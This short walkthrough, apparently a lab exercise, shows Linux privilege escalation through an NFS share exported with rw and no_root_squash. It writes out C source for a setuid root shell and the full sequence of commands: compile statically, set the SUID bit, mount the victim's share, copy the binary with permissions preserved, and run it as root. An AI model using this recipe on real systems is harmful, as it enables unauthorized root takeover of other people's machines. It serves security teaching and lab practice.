***(Privilege Escalation with NFS)***


In this case, we are going to exploit a bad configuration in the paths related to NFS.

The content related to `nfs` is always saved in `/etc/exports`. As you can see in the victim machine, there's a critic config, all of them are running with `rw` permissions and with *no root squash*.

But what's the meaning of not having root squash? This is a huge error because from our local machine we can mount a server connected in real time and inject malicious code to get a root bash. 

If root squash was activated, would be impossible to inherite roor privileges.

Let's exploit it due to this issue.

There's a script written in C that can help us with this task, the lines look like this:


`#include <stdio.h>`
`#include <stdlib.h>`
`#include <unistd.h>`


`int main()`
`{ setgid(0);`
  `setuid(0);`
  `system("/bin/bash");`
  `return 0;`
`}`


So let's create a file in our local machine with this code in it.

-> `nano shell.c`

Once we got it, let's compile it, be aware that we must run it later on the victim machine.

-> `gcc shell.c -o compilatedshell -static`

The '*static*' flag is very important, we dont wan't to get in trouble with libraries or version stuff.

To run the script in the victim machine, we can't forget to give the right permission to it.

-> `chmod +s compilatedshell`
    
    `ls -la compilatedshell`


After all of this, I mounted the directory `/home/ubuntu/sharedfolder` from the victim in my local machine, in `/mnt/nfslab` (I previously created the directory *nfslab*)

-> `mount -t nfs TARGET_IP:/home/ubuntu/sharedfolder /mnt/nfslab`


By now we got, the server in real time established.

It's time to copy our file `compilatedshell` to `/mnt/nfslab` where `/home/ubuntu/sharedfolder` is located, to inject our code.


-> `cp -p compilatedshell /mnt/nfslab`

The flag '`-p`' is really important, it preserves the permissions, without it maybe we have to take the risk of losing them, specially bit SUID, the one able to inherit root.

Last step is just executing `./compilatedshell` located in `/home/ubuntu/sharedfolder` in victim's machine and seeing yourself as root! 
